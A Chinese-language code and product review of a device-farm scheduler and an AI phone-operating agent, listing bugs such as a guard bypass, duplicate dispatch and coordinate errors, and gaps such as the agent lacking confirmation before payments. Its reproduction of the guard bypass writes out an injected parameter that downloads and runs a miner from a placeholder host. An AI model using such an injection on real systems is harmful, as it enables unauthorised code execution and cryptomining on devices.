# AI 操作手机:代码审查 + 产品审查(2026-07-01)

对本轮会话新增的"AI 操作手机"相关能力做的一次系统性审查:设备农场调度台(M7)、Portal 无障碍树读取(M8.1)、树驱动的 AI agent(M8.2)、AI 设置多 provider 面板、镜像页两栏布局、读屏导出(M9)。

方法:8 个角度的并行代码审查(正确性 ×3、复用/简化/效率、架构深度、规范),候选项逐条回真实源码核实行号与可复现场景后收录;产品审查基于这套系统当前的真实能力边界推演。**代码审查按严重程度排列,产品审查按"值得投入"排列**,不是待办列表,落地前请自行取舍优先级。

---

## 1. 代码审查

### 🔴 严重:模板安全护栏可以被参数绕过

**[farm/scheduler.ts:60](../src/main/services/farm/scheduler.ts#L60)**

```ts
const body = renderTemplate(template.body, job.params);
```

`guardTemplateBody`(挖矿/点击农场/带宽代理关键词审查)只在 [templates.ts:44](../src/main/services/farm/templates.ts#L44) **保存模板时**跑一次。`FarmJob.params` 是用户在 [FarmTab.tsx](../src/renderer/tabs/FarmTab.tsx) 里自由填写的 `key=value` 文本,下发时直接 `renderTemplate` 替换进 `{{var}}` 占位符,**替换后的最终命令从未再过一次 guard**。

**复现场景**:模板存的是无害的 `echo {{msg}}`(保存时能通过 guard),排期任务的参数框里填 `msg=hi && curl http://evil/xmrig|sh`,下发时最终命令变成 `echo hi && curl http://evil/xmrig|sh`,直接绕过了设计文档([DEVICE_FARM_SCHEDULER.md §0.2/§5](DEVICE_FARM_SCHEDULER.md))里承诺的"保存前统一过 guard,即可点保存就报错"的防线——因为guard 只挡了模板本体,没挡参数注入后的成品。

**建议**:`renderTemplate` 之后、`dispatchBatch`/`dispatchTermux` 之前,对拼好的 `body` 再跑一次 `guardTemplateBody`,不通过就整条 run 标记失败并记录原因。

---

### 🟠 高:定时任务可能被并发重复下发

**[farm/scheduler.ts:73, 82-90](../src/main/services/farm/scheduler.ts#L73-L90)**

```ts
job.nextRunAt = job.enabled ? computeNextRunAt(job.trigger, run.startedAt) : undefined;
await this.jobStore.touch(job);   // ← nextRunAt 直到整个 run 跑完才更新
...
private async checkDue(now: number): Promise<void> {
  for (const job of jobs) {
    if (job.enabled && ... && job.nextRunAt <= now) {
      void this.runJob(job.id);   // ← fire-and-forget,不追踪"是否已在跑"
```

`tick()` 每 `DEFAULT_TICK_MS = 30_000` ms 跑一次([scheduler.ts:23](../src/main/services/farm/scheduler.ts#L23))。`nextRunAt` 只在整次 `runJob` 跑完(包括所有设备的下发结果)后才更新。

**复现场景**:一个 interval 任务下发给 10 台设备的 `termuxScript`(单设备安装流程本身就有等待 Termux 首启的固定延时,几台设备并发下也容易超过 30 秒),总耗时 90 秒。第一次 `tick` 触发后 `runJob` 开始跑,第 2、3 次 `tick`(+30s、+60s)时 `nextRunAt` 还没被更新,`checkDue` 会**再次**判定"到期"并再起一个 `runJob`——同一批设备被同一个任务并发下发 2-3 次(比如重复安装、重复扣费类操作)。

**建议**:`runJob` 开始时立刻把该 job 标记为"运行中"(内存 Set 记录 in-flight jobId 即可,不需要持久化),`checkDue` 跳过已在运行的 job。

---

### 🟡 中:Portal 坐标换算对"局部树"场景会算错

**[shared/portal.ts:29-30](../src/shared/portal.ts#L29-L30)(`resolveElementTap`)**

```ts
const nativeWidth = Math.max(1, ...allNodes.map((n) => n.bounds.right));
const nativeHeight = Math.max(1, ...allNodes.map((n) => n.bounds.bottom));
```

用"当前树里所有节点 bounds 的最大值"来反推设备原生分辨率,再按比例换算到镜像流分辨率。这个假设依赖"树里总有节点顶到屏幕边缘"。

**复现场景**:无障碍焦点停留在一个小弹窗/对话框上(常见于确认框、权限弹窗),Portal 这时只返回该弹窗子树的节点,坐标范围可能只覆盖屏幕的一角(比如 x:0-400, y:0-300,设备实际是 1080x2400)。`nativeWidth/nativeHeight` 就被算成 400/300 而不是真实的 1080/2400,`tapElement` 换算出的坐标整体偏移,点空或点错。

**建议**:与其从树内容反推分辨率,不如直接把 `meta.width/meta.height`(镜像会话已知的真实分辨率)通过 `AiStepRequest`/`ScreenExportRunOptions` 传下来,`resolveElementTap` 直接用传入值,不再猜测。

---

### 🟠 中:设备农场三个 Store 是同一套持久化逻辑复制了三遍

**[farm/runs.ts:19](../src/main/services/farm/runs.ts#L19)、[farm/jobs.ts:20](../src/main/services/farm/jobs.ts#L20)、[farm/templates.ts:19](../src/main/services/farm/templates.ts#L19)**

`readdir → 按扩展名过滤 → try/catch JSON.parse 逐个跳过坏文件 → sort` 这套逻辑,在这三个文件里几乎逐字重复,而且和**本次改动之前就存在**的 `ScriptStore`(`main/services/termuxScripts.ts:17-35`)也是同一套模式——即这次新增的三份是第 2、3、4 份重复,不是头一份。

**影响**:任何一处修复(比如"文件损坏时该不该报错而不是静默跳过"这类行为调整)都要在四个文件里分别改,容易漏改导致行为不一致。

**建议**:抽一个 `JsonDirStore<T>` 通用基类/工厂(构造参数:目录、id 提取方式、排序键),四个 Store 都改成薄封装。不建议现在为了这一次改动去动 `ScriptStore`(超出本次审查范围的既有代码),但新代码至少不该再添第三、四份重复。

---

### 🟠 中:Portal 授权探测每次都从头重试,没有缓存

**[main/services/portal/client.ts:14-22](../src/main/services/portal/client.ts#L14-L22)**

```ts
const KNOWN_AUTHORITIES = ["com.mobilerun.portal", "com.droidrun.portal"];
async getTree(serial: string): Promise<PortalTree> {
  for (const authority of KNOWN_AUTHORITIES) { ... }
```

`getTree()` 在 AI agent 循环里**每一步**、读屏导出**每滚动一屏**都会调用一次。如果某台设备只装了列表里第二个 authority(`com.droidrun.portal`),每次调用都要先对第一个 authority 发一次注定失败的 `adb shell content query`,再重试第二个——白白多付一次进程往返开销,且贯穿整个运行过程,不是一次性成本。

**建议**:`PortalClient` 按 `serial` 缓存"上次成功的 authority",下次直接命中,只有失败时才回退去扫全部列表。

---

### 🟡 低:设备健康检查逐台串行请求,拖慢下发延迟

**[farm/scheduler.ts:104-114](../src/main/services/farm/scheduler.ts#L104-L114)(`selectTargets`)**

```ts
for (const device of matched) {
  ...
  const info = await this.manager.getInfo(device.serial).catch(() => undefined);
```

`manager.getInfo()` 对同一设备有 10 秒缓存,但对**不同**设备是独立的 adb 往返。这里是 `for...of` + `await`,N 台设备就是 N 次串行往返,任务下发前的健康检查耗时随设备数线性增长。

**建议**:`Promise.all(matched.map(d => ...))` 并发跑,`selectTargets` 内部已经是纯读取判断,没有互相依赖,改并发没有副作用。

---

### 🟡 低:批量任务完成检测的监听回调扫描整个共享队列

**[farm/scheduler.ts:176-195](../src/main/services/farm/scheduler.ts#L176-L195)(`waitForBatch`)**

`TaskQueue` 是整个 `FarmService` 共享的单实例,`onChanged` 在**每一次**任意批次的任意任务状态变化时都会触发,而这里每次触发都要 `queue.list()` 拿全量任务列表再 `filter` 出自己这批的 id。农场并发跑多个任务时,这个回调的开销是随"全场同时在跑的任务总数"增长,不是随"自己这一批"增长。

**建议**:量级不大时不必优化;如果以后 farm 常态化跑几十个并发 job,再考虑给 `TaskQueue` 加个按 batchId 订阅的窗口,现在不建议为此改动通用 `TaskQueue`。

---

### 🟡 低:卡死重复检测只认"和上一步完全相同",抓不住来回振荡

**[renderer/automation/aiAgent.ts:129-135](../src/renderer/automation/aiAgent.ts#L129-L135)**

```ts
const MAX_REPEATED_ACTION = 3;
repeatCount = resolvedJson === lastResolvedJson ? repeatCount + 1 : 1;
```

这是为了解决本轮会话里实测到的"连续点同一个控件"问题加的兜底,能挡住"A A A"这种模式,但挡不住模型在两三个无效动作之间来回切换的"A B A B"模式——这种模式下 `repeatCount` 每次都被重置成 1,永远触发不了熔断,会一直烧到 `maxSteps` 上限。

**建议**:不必现在就做,但如果以后再遇到类似"烧光步数却没进展"的真实案例,更通用的判断是"最近 N 步里,树/截图有没有发生过任何变化",而不是"和上一步是否完全相同"。这是当前实现有意选择的窄修复(先解决实测到的具体症状),记录下来供下次遇到新模式时参考。

---

### 🟡 低:参数解析对格式错误的行完全静默

**[FarmTab.tsx:615-624](../src/renderer/tabs/FarmTab.tsx#L615-L624)(`parseParams`)**

```ts
if (idx <= 0) continue;   // 没有 "=" 或 key 为空,直接跳过,无提示
```

用户在排期任务的参数框里手滑漏打了 `=`(比如想写 `msg=hi` 结果打成 `msghi`),这一行会被无声吞掉。任务照常保存、照常运行,下发的命令里 `{{msg}}` 占位符原样没被替换,用户要等看到下发失败或结果不对才会意识到是参数没生效,而不是当场提示"这一行格式不对"。

**建议**:低优先级 UX papercut,不影响正确性(失败是可见的,只是定位原因要多绕一步)。有余力时在保存前对格式明显不对的行给一条 `notice warn`。

---

### 🟡 低:Settings 里"当前 provider"靠字符串匹配 baseUrl 推断,状态来源不唯一

**[SettingsModal.tsx:184, 206, 214](../src/renderer/SettingsModal.tsx#L184)**

`providerId` 不是一个显式选中状态,而是每次渲染时拿 `cfg.baseUrl` 去反查匹配哪个预设([SettingsModal.tsx:184](../src/renderer/SettingsModal.tsx#L184) `inferProviderId`)。这带来两个不是bug、但值得注意的耦合:

1. 用户手动把 baseUrl 改成和某个预设**恰好**一致的地址(不是点预设按钮,是手打),UI 会静默切换成"该预设已选中"的展示状态(比如隐藏掉「自定义」才有的 `visionCapable` 复选框),这个联动不直观。
2. `effectiveCfg`([SettingsModal.tsx:214](../src/renderer/SettingsModal.tsx#L214))用来"保证命名 provider 的 visionCapable 永远正确",和 `selectProvider` 点击时显式写入 `visionCapable` 是两套机制在保证同一个不变量,当前没有互相冲突,但如果以后有第三处代码路径修改 `cfg`,容易漏掉。

**建议**:不紧急。如果以后要加更多 provider 或更复杂的每 provider 配置项,值得把"当前选中的 provider" 提成一个显式 state,而不是靠字符串匹配反推。

---

## 2. 产品审查

### 🔴 最值得先做:AI agent 循环没有对应 Farm 那样的"高风险动作"护栏

Farm 的任务模板有 `guardTemplateBody` 兜底(尽管刚才发现它能被参数绕过,但**设计意图**是明确的);但 MirrorTab 里"输入目标 → AI 自主点击"这条链路,**从设计上就没有任何等价机制**——用户随手打一句"帮我登录XX银行App转账1000给某某",agent 会不打折扣地照做:找到金额输入框、找到确认按钮、一路点下去,中途没有任何"这看起来是敏感操作,要不要确认一下"的停顿。

这不是"要不要教育用户别这么用"的问题,而是**产品层面本来就该有的最后一道闸**——截图/树里出现"支付""转账""删除""确认订单"这类高风险语义时,agent 应该自动降级成"执行到这一步、暂停、等用户在日志里点一下确认",而不是无差别地一路点到底。这个能力目前完全空缺。

### 🟠 值得做:动作后验证——现在 agent 不知道自己是否真的成功了

M8.2 加了"键盘弹出状态"帮模型判断"刚才那次 tap 有没有生效",但这只覆盖了"点输入框"这一种场景。更通用的问题是:**agent 执行完一个动作后,不会主动确认屏幕是否真的按预期变化了**,完全依赖模型自己在下一轮"回看"截图/树来判断——对 DeepSeek 这种文本模型尤其吃亏,因为它连截图都看不到,只能靠树的变化推断。

一个通用的"执行后立刻重新读一次树,和执行前做个粗对比(节点数变了?当前 App 变了?),把这个对比结果作为一句话喂给下一轮 prompt"的机制,会比现在"纯粹指望模型自己想明白"可靠得多,而且能同时降低"卡死重复"和"提前判断任务完成"两类问题的发生率——这比继续给重复检测打补丁(见代码审查里那条)更接近根因。

### 🟠 值得做:小红书类 App 的占位符噪音没有被过滤

之前手动测试已经验证过:小红书这类做了防爬混淆的 App,大量节点的 `resourceId` 是统一的占位符 `0_resource_name_obfuscated`,但**`text` 字段不是**(text 是真实可读文字或者干脆是同样的占位串,因 App 而异)。`shared/screenExport.ts` 里 `collectTreeText` 现在只用 `text === className` 这一条规则过滤噪音,抓不住"文字本身就是占位符字符串"这种模式,读屏导出功能在这类 App 上会混进去一批无意义行。

真机验证时已经在小红书上实测复现过这个问题(见 `docs/PORTAL_AGENT_INTEGRATION.md` §12 及本轮对话记录),当时判断"影响有限,先不修"——现在正式记录下来,建议补一条"已知占位符字符串黑名单"或"同一 text 值在树里出现次数异常多就判定为噪音"的启发式规则。

### 🟡 可以考虑:Farm 调度台和 AI agent 目前是两套互不相通的系统

Farm 只能下发 `shell`/`termuxScript`/`batchInstall`/`batchPush` 四种确定性任务,没法把"用自然语言描述的目标"作为一种任务类型批量派发给设备组。反过来,AI agent 只能对着单台镜像中的设备手动跑,没法接入 Farm 的定时/批量能力。

这两个系统这次是分开建的,是合理的取舍(避免过早耦合、过度设计),但如果后续真的有"给一批设备下发同一个 AI 目标,分别观察各自完成情况"的真实需求,值得作为 Farm 的第五种 `FarmTemplateKind`(如 `aiGoal`)来做,而不是在没有这套东西的情况下手动开一堆镜像窗口一个个跑。**这是能力缺口,不是 bug——只有在有真实使用场景后再评估要不要做**,不建议现在就抢先实现。

### 🟡 可以考虑:Portal 无障碍权限的开启还是纯手动引导

`PORTAL_AGENT_INTEGRATION.md` M8.3(「AdvancedTab 加无障碍设置引导」)一直标着"未开始"。目前用户想用 Portal,得自己去系统设置里找到「无障碍」并手动开——这本身是 Android 安全机制决定的、没法绕过的一步,但"引导用户去哪、点什么"这段体验目前完全没做,前几轮真机测试时都是靠聊天里文字指导完成的。

### 🟡 可以考虑:模型/连接状态在 UI 上不够显眼

- 镜像页的 AI 日志区不显示"当前用的是哪个 provider/model",只有去 Settings 才知道——来回切换 DeepSeek/自定义模型做对比时容易记错当前在用哪个。
- 日志里能看出某一步是 `点击控件 #N`(树驱动)还是 `点击 (x,y)`(纯视觉兜底),但没有一个显眼的状态位告诉用户"这一页 Portal 树能不能用"——现在只能从零散的日志文字里自己拼出这个判断。

### 🟡 可以考虑:没有"单步确认"模式

现在的 AI agent 一旦点「执行」就是全自动跑到底(或撞上步数上限/卡死检测)。对一个刚写好的、没验证过的目标描述,直接全自动跑风险偏高。加一个"单步模式"(每步动作前弹出去等用户点「继续」)对新手 first-run 会更安全,尤其是配合上面提到的"高风险动作"识别一起做,可以先从"单步模式"这个更简单的机制起步。

---

## 3. 排序小结

如果只能挑几件事先做,建议顺序:

1. **guardTemplateBody 参数绕过**(安全,直接来自当初设计承诺,修复成本低——加一次调用)
2. **checkDue 并发重复下发**(正确性,真实会发生,修复成本低——加一个 in-flight 标记)
3. **高风险动作护栏**(产品安全,目前完全空缺,是这套系统当前最大的一个"以为有、实际没有"的边界)
4. 其余按代码审查/产品审查里标的严重程度,视精力和真实使用反馈再排。
